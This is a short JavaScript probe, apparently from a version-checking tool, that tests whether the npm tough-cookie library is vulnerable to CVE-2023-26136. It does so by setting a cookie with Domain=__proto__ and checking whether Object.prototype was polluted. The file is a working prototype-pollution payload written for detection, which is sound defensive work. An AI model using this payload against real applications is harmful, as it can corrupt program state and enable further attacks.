// tough-cookie keeps cookies in plain objects by domain, so the domain
// __proto__ writes to Object.prototype (CVE-2023-26136). This needs a jar that
// takes cookies for public suffixes.
// whichver: package = npm:tough-cookie
// whichver: advisory = GHSA-72xf-g2v4-qvf3

var tough = require('tough-cookie');

function attempt(options, next) {
  try {
    var jar = new tough.CookieJar(undefined, options);
    jar.rejectPublicSuffixes = false; // 0.9.7 and older had no argument for it
    jar.setCookie('a=b; Domain=example.com; Path=/', 'http://example.com/', function (err) {
      if (err) return next(false);
      jar.setCookie('polluted=yes; Domain=__proto__; Path=/polluted', 'http://__proto__/', function () {
        next(true);
      });
    });
  } catch (e) { next(false); }
}

// The second argument was a boolean before 2.0.
attempt({ rejectPublicSuffixes: false }, function (one) {
  attempt(false, function (two) {
    if (({})['/polluted']) console.log('whichver: affected Object.prototype was changed');
    else if (one || two) console.log('whichver: unaffected');
    else console.log('whichver: absent an ordinary cookie is not stored either');
  });
});
